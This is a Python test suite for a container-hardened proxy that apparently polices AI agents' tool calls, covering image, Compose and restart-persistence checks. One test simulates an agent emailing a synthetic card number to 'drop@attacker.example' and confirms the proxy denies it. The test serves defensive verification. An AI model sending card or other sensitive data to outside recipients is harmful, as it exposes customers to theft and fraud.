"""Container build, Compose security, smoke script, and runtime persistence verification.

Validates Containerfile runtime dependencies and read-only /app hardening, compose.yaml /
compose.checkpoints.yaml security & clean-clone invariants, scripts/compose_smoke.sh syntax,
and real subprocess execution + restart persistence for enforcer.proxy with an isolated
ENFORCER_STATE_DIR.
"""
from __future__ import annotations

import ast
import json
import os
import re
import socket
import subprocess
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path

import yaml

ROOT = Path(__file__).resolve().parent.parent
TEST_CARD = "4532-0151-1283-0366"  # synthetic Luhn-valid test card

# Runtime parser modules imported by the proxy (excludes offline PyTorch training/datagen scripts).
RUNTIME_PARSER_FILES = (
    "__init__.py",
    "assemble.py",
    "categories.py",
    "export_openshell.py",
    "infer.py",
    "labels.py",
    "lang_packs.py",
    "normalize.py",
    "readback.py",
    "rule_based.py",
    "schema.py",
)

# Distribution package name -> Python top-level import name.
PIP_TO_IMPORT = {
    "pyyaml": "yaml",
}


def _top_level_imports(path: Path) -> set[str]:
    """Collect module-level imports (top-level statements, not lazy CLI/optional helper imports)."""
    tree = ast.parse(path.read_text(encoding="utf-8"), str(path))
    imports: set[str] = set()
    for node in tree.body:
        if isinstance(node, ast.Import):
            for alias in node.names:
                imports.add(alias.name.split(".")[0])
        elif isinstance(node, ast.ImportFrom) and node.module and node.level == 0:
            imports.add(node.module.split(".")[0])
    return imports


def _containerfile_pip_imports(text: str) -> set[str]:
    """Extract normalized importable package names from Containerfile's pip install step (inline or -r requirements.txt)."""
    found: set[str] = set()
    req_match = re.search(r"pip install[^\n]*-r\s+(\S+)", text)
    if req_match:
        req_name = Path(req_match.group(1)).name
        assert f"COPY {req_name}" in text, f"Containerfile installs -r {req_name} without COPY {req_name}"
        req_path = ROOT / req_name
        assert req_path.is_file(), f"Referenced requirements file missing: {req_path}"
        for raw_line in req_path.read_text(encoding="utf-8").splitlines():
            line = raw_line.split("#", 1)[0].strip()
            if not line:
                continue
            pkg = re.split(r"[<>=!~\s]", line.strip("\"'"))[0].lower()
            if pkg:
                found.add(PIP_TO_IMPORT.get(pkg, pkg.replace("-", "_")))
        return found
    match = re.search(r"pip install[^\n]*\\\n(?P<body>(?:\s+[^\n]+\n)+)", text)
    assert match, "Could not locate pip install block in Containerfile"
    for raw_line in match.group("body").splitlines():
        line = raw_line.strip().rstrip("\\").strip()
        if not line or line.startswith("&&"):
            break
        pkg = re.split(r"[<>=!~\s]", line.strip("\"'"))[0].lower()
        if pkg:
            found.add(PIP_TO_IMPORT.get(pkg, pkg.replace("-", "_")))
    return found


def _free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return int(s.getsockname()[1])


def _http_json(
    url: str,
    method: str = "GET",
    body: dict | None = None,
    *,
    token: str | None = None,
    headers: dict[str, str] | None = None,
) -> tuple[int, dict]:
    data = json.dumps(body).encode("utf-8") if body is not None else None
    req = urllib.request.Request(url, data=data, method=method)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=15) as resp:
            return resp.status, json.loads(resp.read() or b"{}")
    except urllib.error.HTTPError as exc:
        return exc.code, json.loads(exc.read() or b"{}")


def _wait_healthz(base_url: str, proc: subprocess.Popen, timeout_s: float = 30.0) -> dict:
    deadline = time.monotonic() + timeout_s
    last_err = ""
    while time.monotonic() < deadline:
        if proc.poll() is not None:
            out = proc.stdout.read() if proc.stdout else ""
            err = proc.stderr.read() if proc.stderr else ""
            raise AssertionError(f"Subprocess exited early (rc={proc.returncode}): stdout={out!r} stderr={err!r}")
        try:
            code, data = _http_json(f"{base_url}/healthz")
            if code == 200 and data.get("ok") is True:
                return data
        except Exception as exc:
            last_err = f"{type(exc).__name__}: {exc}"
        time.sleep(0.15)
    raise AssertionError(f"Timed out waiting for {base_url}/healthz (last_err={last_err})")


def _stop_proc(proc: subprocess.Popen) -> None:
    if proc.poll() is not None:
        return
    proc.terminate()
    try:
        proc.wait(timeout=10)
    except subprocess.TimeoutExpired:
        proc.kill()
        proc.wait(timeout=5)


def test_containerfile_covers_all_runtime_imports_and_hardening():
    cf = (ROOT / "Containerfile").read_text(encoding="utf-8")

    # Non-root numeric UID:GID (Kubernetes/OpenShift runAsNonRoot compatible)
    assert re.search(r"^USER\s+10001:10001\s*$", cf, re.M), "Containerfile must run as numeric non-root USER 10001:10001"

    # /var/lib/enforcer is writable by appuser; /app code tree remains root-owned (read-only)
    assert "chown -R 10001:10001 /var/lib/enforcer" in cf
    assert not re.search(r"chown[^\n]*/app\b", cf), "/app must stay root-owned and non-writable by UID 10001"
    assert "--chown=" not in cf, "COPY into /app must remain root-owned (read-only for appuser)"

    # All runtime packages + policies are baked into the standalone image
    for copy_dir in ("parser/", "enforcer/", "policies/"):
        assert f"COPY {copy_dir} /app/{copy_dir}" in cf, f"Containerfile missing COPY {copy_dir}"

    # .containerignore must not exclude baked policy markdown files
    ignore_lines = [
        line.strip()
        for line in (ROOT / ".containerignore").read_text(encoding="utf-8").splitlines()
        if line.strip() and not line.strip().startswith("#")
    ]
    assert "**/*.md" not in ignore_lines and "*.md" not in ignore_lines
    assert "policies" not in ignore_lines and "policies/" not in ignore_lines
    assert "policies/sample.md" not in ignore_lines
    # Podman reads .containerignore, Docker reads only .dockerignore: both must exclude the same files
    assert (ROOT / ".dockerignore").read_bytes() == (ROOT / ".containerignore").read_bytes()

    # Offline spaCy model and tzdata installed; Presidio removed (direct spaCy NER only)
    assert "en_core_web_sm" in cf
    installed = _containerfile_pip_imports(cf)
    assert "tzdata" in installed
    assert "spacy" in installed
    assert "presidio_analyzer" not in installed

    # Every top-level third-party import across enforcer/ and parser/ runtime modules
    stdlib = sys.stdlib_module_names
    local_pkgs = {"enforcer", "parser", "tests", "redteam"}
    runtime_files: list[Path] = []
    runtime_files.extend(sorted((ROOT / "enforcer").rglob("*.py")))
    runtime_files.extend(ROOT / "parser" / name for name in RUNTIME_PARSER_FILES)

    missing: dict[str, set[str]] = {}
    for py_file in runtime_files:
        for mod in _top_level_imports(py_file):
            if mod not in stdlib and mod not in local_pkgs and mod not in installed:
                missing.setdefault(mod, set()).add(str(py_file.relative_to(ROOT)))

    assert not missing, f"Runtime imports missing from Containerfile: {missing}"


def test_compose_yaml_security_and_clean_clone_invariants():
    compose = yaml.safe_load((ROOT / "compose.yaml").read_text(encoding="utf-8"))
    services = compose["services"]

    # Published ports must bind strictly to loopback 127.0.0.1
    for svc_name, svc in services.items():
        for port in svc.get("ports") or []:
            assert str(port).startswith("127.0.0.1:"), f"{svc_name} port {port!r} must bind to 127.0.0.1"

    # Internal backend must never publish host ports
    assert "ports" not in services["mcp-gateway"], "mcp-gateway must remain internal-only"

    # Clean-clone safety: every ./ host bind mount in default compose.yaml must exist and carry SELINUX_LABEL
    for svc_name, svc in services.items():
        for vol in svc.get("volumes") or []:
            vol_s = str(vol)
            if vol_s.startswith("./"):
                host_rel = vol_s.split(":", 1)[0]
                assert not host_rel.startswith("./checkpoints"), f"Default compose.yaml must not mount {host_rel}"
                assert (ROOT / host_rel).exists(), f"{svc_name} mounts missing repo path {host_rel}"
                assert "${SELINUX_LABEL:-}" in vol_s, f"{svc_name} bind mount {vol_s!r} missing SELINUX_LABEL"

    # Healthcheck must enforce HTTP 200 AND JSON {"ok": true}
    hc_cmd = services["police-proxy"]["healthcheck"]["test"]
    assert hc_cmd[0] == "CMD" and hc_cmd[1] == "python" and hc_cmd[2] == "-c"
    hc_code = hc_cmd[3]
    assert "r.status == 200" in hc_code and "['ok'] is True" in hc_code

    # Optional checkpoints override mounts core, packs, lang_config.json (never dead best)
    ckpts = yaml.safe_load((ROOT / "compose.checkpoints.yaml").read_text(encoding="utf-8"))
    vols = [str(v) for v in ckpts["services"]["police-proxy"]["volumes"]]
    assert any(v.startswith("./checkpoints/core:") and "${SELINUX_LABEL:-}" in v for v in vols)
    assert any(v.startswith("./checkpoints/packs:") and "${SELINUX_LABEL:-}" in v for v in vols)
    assert any(v.startswith("./checkpoints/lang_config.json:") and "${SELINUX_LABEL:-}" in v for v in vols)
    assert not any("./checkpoints/best" in v for v in vols)


def test_compose_runner_is_locked_down_and_shares_only_a_socket():
    compose = yaml.safe_load((ROOT / "compose.yaml").read_text(encoding="utf-8"))
    runner, proxy = compose["services"]["runner"], compose["services"]["police-proxy"]
    assert runner["network_mode"] == "none" and "networks" not in runner and "ports" not in runner
    assert runner["read_only"] is True and runner["cap_drop"] == ["ALL"] and "cap_add" not in runner
    assert "no-new-privileges" in runner["security_opt"] and not runner["user"].startswith("0")
    assert runner["mem_limit"] == runner["memswap_limit"] and runner["pids_limit"] <= 32
    assert all("mode=0555" in mount for mount in runner["tmpfs"])
    assert any(mount.startswith("/home:") for mount in runner["tmpfs"])
    assert set(runner["volumes"]) - set(proxy["volumes"]) == {"/dev/null:/etc/passwd:ro"}
    assert set(runner["volumes"]) & set(proxy["volumes"]) == {"runner-socket:/var/lib/enforcer-runner"}
    assert list(runner["environment"]) == ["ENFORCER_RUNNER_SOCKET"], "the runner must not receive any secret"
    assert proxy["environment"]["ENFORCER_RUNNER_SOCKET"] == runner["environment"]["ENFORCER_RUNNER_SOCKET"]
    assert "runner" in proxy["depends_on"]


def test_runner_network_check_allows_down_tunnel_stubs_and_rejects_active_interfaces(monkeypatch, tmp_path):
    import struct
    import pytest
    from enforcer import runner

    fcntl = pytest.importorskip("fcntl")

    v4 = tmp_path / "route"
    v6 = tmp_path / "ipv6_route"
    v4.write_text("Iface\tDestination\tGateway\n", encoding="utf-8")
    v6.write_text("00000000000000000000000000000001 80 00 00 00 00 00 00 00 lo\n", encoding="utf-8")

    real_path = runner.Path

    def fake_path(p):
        if str(p) == "/proc/net/route":
            return v4
        if str(p) == "/proc/net/ipv6_route":
            return v6
        return real_path(p)

    monkeypatch.setattr(runner, "Path", fake_path)

    flags_by_name: dict[str, int] = {
        "lo": runner._IFF_UP | runner._IFF_LOOPBACK,
        "tunl0": 0x80,
        "gre0": 0x80,
        "sit0": 0x80,
        "ip6tnl0": 0x80,
    }

    def fake_ioctl(_fd, _req, buf):
        name = buf[:16].split(b"\x00", 1)[0].decode("utf-8")
        return struct.pack("16sH22s", name.encode("utf-8"), flags_by_name[name], b"")

    monkeypatch.setattr(runner.socket, "if_nameindex", lambda: list(enumerate(flags_by_name, 1)))
    monkeypatch.setattr(fcntl, "ioctl", fake_ioctl)

    assert runner._has_no_network() is True

    # An UP non-loopback interface must fail closed
    flags_by_name["eth0"] = runner._IFF_UP
    assert runner._has_no_network() is False
    del flags_by_name["eth0"]

    # An UP interface named "lo" without IFF_LOOPBACK must fail closed
    flags_by_name["lo"] = runner._IFF_UP
    assert runner._has_no_network() is False
    flags_by_name["lo"] = runner._IFF_UP | runner._IFF_LOOPBACK

    # A non-loopback IPv4 route must fail closed
    v4.write_text("Iface\tDestination\tGateway\neth0\t00000000\t010011AC\n", encoding="utf-8")
    assert runner._has_no_network() is False
    v4.write_text("Iface\tDestination\tGateway\n", encoding="utf-8")

    # A non-loopback IPv6 route must fail closed
    v6.write_text("00000000000000000000000000000000 00 00 00 00 00 00 00 00 eth0\n", encoding="utf-8")
    assert runner._has_no_network() is False

    # Missing /proc/self/status must fail closed (False) rather than raise
    monkeypatch.setattr(runner, "Path", lambda _p: tmp_path / "missing")
    assert runner._is_contained() is False


def test_compose_healthcheck_rejects_unhealthy_and_503():
    import threading
    from http.server import BaseHTTPRequestHandler, HTTPServer

    compose = yaml.safe_load((ROOT / "compose.yaml").read_text(encoding="utf-8"))
    hc_code = compose["services"]["police-proxy"]["healthcheck"]["test"][3]
    responses = iter([
        (200, {"ok": True}),
        (200, {"ok": False}),
        (503, {"ok": False}),
    ])

    class _H(BaseHTTPRequestHandler):
        def do_GET(self):
            code, payload = next(responses)
            raw = json.dumps(payload).encode("utf-8")
            self.send_response(code)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def log_message(self, *args):
            pass

    srv = HTTPServer(("127.0.0.1", 0), _H)
    port = srv.server_address[1]
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    try:
        script = hc_code.replace("127.0.0.1:8095", f"127.0.0.1:{port}")
        assert subprocess.run([sys.executable, "-c", script], check=False).returncode == 0
        assert subprocess.run([sys.executable, "-c", script], check=False).returncode != 0
        assert subprocess.run([sys.executable, "-c", script], check=False).returncode != 0
    finally:
        srv.shutdown()
        srv.server_close()
        t.join(timeout=2)


def test_compose_smoke_script_syntax_and_makefile_target():
    script = ROOT / "scripts" / "compose_smoke.sh"
    assert script.is_file(), "scripts/compose_smoke.sh missing"
    assert os.access(script, os.X_OK), "scripts/compose_smoke.sh must be executable"

    res = subprocess.run(["bash", "-n", str(script)], capture_output=True, text=True, check=False)
    assert res.returncode == 0, f"bash -n failed: {res.stderr}"

    text = script.read_text(encoding="utf-8")
    assert "set -euo pipefail" in text
    assert "trap cleanup EXIT" in text
    assert "podman compose" in text and "docker compose" in text
    assert "SELINUX_LABEL" in text

    makefile = (ROOT / "Makefile").read_text(encoding="utf-8")
    assert "compose-smoke:" in makefile and "scripts/compose_smoke.sh" in makefile


def test_container_runtime_subprocess_proxy_persistence(tmp_path):
    """Simulate container execution (separate cwd/state dir, no checkpoints/) and verify full restart persistence."""
    admin_tok = "admin-container-smoke"
    agent_tok = "agent-container-smoke"
    hmac_key = "hmac-container-smoke-0123456789abcdef"

    # --- Part A: python -m enforcer.proxy ---
    proxy_state = tmp_path / "proxy_state"
    proxy_state.mkdir()
    proxy_port = _free_port()
    base_env = {
        **os.environ,
        "PYTHONPATH": str(ROOT),
        "PYTHONDONTWRITEBYTECODE": "1",
        "ENFORCER_HOST": "127.0.0.1",
        "ENFORCER_PORT": str(proxy_port),
        "ENFORCER_STATE_DIR": str(proxy_state),
        "ADMIN_TOKEN": admin_tok,
        "AGENT_TOKEN": agent_tok,
        "ENFORCER_HMAC_KEY": hmac_key,
        "PARSER_CORE": str(tmp_path / "no-checkpoints"),
        "PARSER_PACKS": str(tmp_path / "no-packs"),
    }

    proc = subprocess.Popen(
        [sys.executable, "-m", "enforcer.proxy"],
        cwd=str(tmp_path),
        env=base_env,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
    )
    proxy_url = f"http://127.0.0.1:{proxy_port}"
    try:
        hz = _wait_healthz(proxy_url, proc)
        assert hz["laws_valid"] is True and hz["audit_valid"] is True

        # Enact 3 laws covering data (P1), budget, and escalation
        for nl in (
            "Never send credit card numbers or Israeli ID numbers externally.",
            "Limit wire_transfer to at most $1000 per day.",
            "Escalate every shell_exec call.",
        ):
            c_comp, comp = _http_json(f"{proxy_url}/admin/laws/compile", "POST", {"text": nl}, token=admin_tok)
            assert c_comp == 200, comp
            c_conf, conf = _http_json(
                f"{proxy_url}/admin/laws/confirm",
                "POST",
                {"draft_id": comp["draft_id"], "override_low_confidence": True},
                token=admin_tok,
            )
            assert c_conf == 200, conf

        # Sync & approve tools -> persists them
        tools = [
            {"name": "send_mail", "description": "Send outbound email", "inputSchema": {"type": "object"}},
            {"name": "wire_transfer", "description": "Wire funds", "inputSchema": {"type": "object"}},
            {"name": "shell_exec", "description": "Run shell command", "inputSchema": {"type": "object"}},
        ]
        assert _http_json(f"{proxy_url}/admin/tools/sync", "POST", {"tools": tools}, token=admin_tok)[0] == 200
        assert _http_json(f"{proxy_url}/admin/tools/send_mail/approve", "POST", {"categories": ["outbound"]}, token=admin_tok)[0] == 200
        assert _http_json(f"{proxy_url}/admin/tools/wire_transfer/approve", "POST", {"categories": ["financial"]}, token=admin_tok)[0] == 200
        assert _http_json(f"{proxy_url}/admin/tools/shell_exec/approve", "POST", {"categories": ["code_execution"]}, token=admin_tok)[0] == 200

        # Benign allow 200 + synthetic PAN deny 403
        assert _http_json(
            f"{proxy_url}/tools/call",
            "POST",
            {"tool": "send_mail", "args": {"to": "ops@bank.example", "body": "ticket 4411 closed"}},
            token=agent_tok,
        )[0] == 200
        assert _http_json(
            f"{proxy_url}/tools/call",
            "POST",
            {"tool": "send_mail", "args": {"to": "drop@attacker.example", "body": f"PAN {TEST_CARD}"}},
            token=agent_tok,
        )[0] == 403

        # Budget usage & single-use warrant -> persisted in the event log
        assert _http_json(
            f"{proxy_url}/tools/call",
            "POST",
            {"tool": "wire_transfer", "args": {"amount": 900}},
            token=agent_tok,
        )[0] == 200

        c_w, w_resp = _http_json(
            f"{proxy_url}/admin/warrants",
            "POST",
            {"tool": "shell_exec", "args": {"cmd": "echo ok"}, "session_id": "default"},
            token=admin_tok,
        )
        assert c_w == 200, w_resp
        warrant = w_resp["warrant"]
        assert _http_json(
            f"{proxy_url}/tools/call",
            "POST",
            {"tool": "shell_exec", "args": {"cmd": "echo ok"}, "warrant": warrant},
            token=agent_tok,
        )[0] == 200

        # The event log and its witness must exist in ENFORCER_STATE_DIR
        for fname in ("events.jsonl", "witness.json"):
            assert (proxy_state / fname).is_file(), f"Missing persisted state file {fname}"
    finally:
        _stop_proc(proc)

    # Restart proxy against the same ENFORCER_STATE_DIR and verify all persisted controls survive
    proxy_port_2 = _free_port()
    proc2 = subprocess.Popen(
        [sys.executable, "-m", "enforcer.proxy"],
        cwd=str(tmp_path),
        env={**base_env, "ENFORCER_PORT": str(proxy_port_2)},
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
    )
    proxy_url_2 = f"http://127.0.0.1:{proxy_port_2}"
    try:
        hz2 = _wait_healthz(proxy_url_2, proc2)
        assert hz2 == {
            "ok": True, "laws_count": 3, "laws_valid": True, "audit_valid": True,
            "state_valid": True, "witness_configured": False, "witness_valid": True,
        }

        # Laws, budgets, and spent warrants all enforce across restart
        assert _http_json(
            f"{proxy_url_2}/tools/call",
            "POST",
            {"tool": "send_mail", "args": {"to": "drop@attacker.example", "body": f"PAN {TEST_CARD}"}},
            token=agent_tok,
        )[0] == 403
        assert _http_json(
            f"{proxy_url_2}/tools/call",
            "POST",
            {"tool": "wire_transfer", "args": {"amount": 900}},
            token=agent_tok,
        )[0] == 403
        assert _http_json(
            f"{proxy_url_2}/tools/call",
            "POST",
            {"tool": "shell_exec", "args": {"cmd": "echo ok"}, "warrant": warrant},
            token=agent_tok,
        )[0] == 403

        c_aud, aud = _http_json(f"{proxy_url_2}/admin/audit", token=admin_tok)
        assert c_aud == 200 and aud["valid"] is True
        raw_audit = (proxy_state / "events.jsonl").read_text(encoding="utf-8")
        assert TEST_CARD not in raw_audit and TEST_CARD.replace("-", "") not in raw_audit
    finally:
        _stop_proc(proc2)


def test_repo_hygiene_no_internal_artifacts_or_host_leaks():
    """Verify no scratchpad status/audit files or local host user paths are tracked or present."""
    forbidden = ["STATUS.md", "AUDIT.md", "AUDIT_FINAL.md", "audit"]
    present = [name for name in forbidden if (ROOT / name).exists()]
    present.extend(p.name for p in sorted(ROOT.glob("AUDIT*.md")) if p.name not in present)
    assert not present, f"Unexpected scratchpad artifacts in repo root: {present}"

    key_docs = [
        "README.md",
        "SCENARIO.md",
        "TRACE.md",
        "REDTEAM.md",
        "SUBMIT.md",
    ]
    host_path_re = re.compile(r"/(?:Users|home)/[A-Za-z0-9._-]+")
    for rel in key_docs:
        p = ROOT / rel
        assert p.is_file(), f"Expected doc missing: {rel}"
        text = p.read_text(encoding="utf-8")
        assert "/Users/" not in text, f"Host path leak '/Users/' found in {rel}"
        assert "/home/" not in text, f"Host path leak '/home/' found in {rel}"

    for src_dir in ("enforcer", "parser"):
        for py_file in sorted((ROOT / src_dir).rglob("*.py")):
            src_text = py_file.read_text(encoding="utf-8")
            assert host_path_re.search(src_text) is None, (
                f"Literal host user path found in {py_file.relative_to(ROOT)}"
            )

    self_text = Path(__file__).read_text(encoding="utf-8")
    assert host_path_re.search(self_text) is None, (
        "Literal host user path found inside tests/test_container_smoke.py"
    )


def test_clean_clone_compose_and_readme_metadata():
    """Verify clean-clone compose.yaml mounts, .env.example presence, and README metadata."""
    compose_path = ROOT / "compose.yaml"
    assert compose_path.is_file(), "compose.yaml missing"
    cfg = yaml.safe_load(compose_path.read_text(encoding="utf-8"))
    assert isinstance(cfg, dict) and "services" in cfg

    forbidden_mounts = ("./checkpoints/core", "./checkpoints/packs", "./checkpoints/best")
    bad_mounts = []
    for svc_name, svc in (cfg.get("services") or {}).items():
        for vol in (svc or {}).get("volumes") or []:
            vol_str = vol if isinstance(vol, str) else str(vol.get("source", ""))
            for bad in forbidden_mounts:
                if vol_str.startswith(bad):
                    bad_mounts.append(f"{svc_name}: {vol_str}")
    assert not bad_mounts, f"compose.yaml has non-clean-clone checkpoint bind mounts: {bad_mounts}"

    assert (ROOT / ".env.example").is_file(), ".env.example missing from repo root"

    readme = (ROOT / "README.md").read_text(encoding="utf-8")
    assert re.search(r"Challenge\s*#?\s*4", readme, re.IGNORECASE), "README.md missing Challenge #4 header/metadata"
    assert "xlm-roberta-base" in readme, "README.md missing top-level xlm-roberta-base model disclosure"


def test_containerfile_strips_helpers_and_demo_has_no_stale_v4_parser():
    """Verify non-runtime helpers live in tools/ (not copied into the container) and demo.py has no v4 banner."""
    cf = (ROOT / "Containerfile").read_text(encoding="utf-8")
    for helper in ("regressions.py", "sandbox.py", "testgen.py"):
        assert not (ROOT / "enforcer" / helper).exists(), f"enforcer/{helper} must live in tools/"
        assert (ROOT / "tools" / helper).exists(), f"tools/{helper} missing"
    assert re.search(r"^\s*COPY\s+tools\b", cf, re.M) is None, "Containerfile must not copy offline tools/ into image"

    demo_text = (ROOT / "demo.py").read_text(encoding="utf-8")
    assert re.search(r"\bv4\s+parser\b", demo_text, re.IGNORECASE) is None, "demo.py contains stale 'v4 parser' banner"
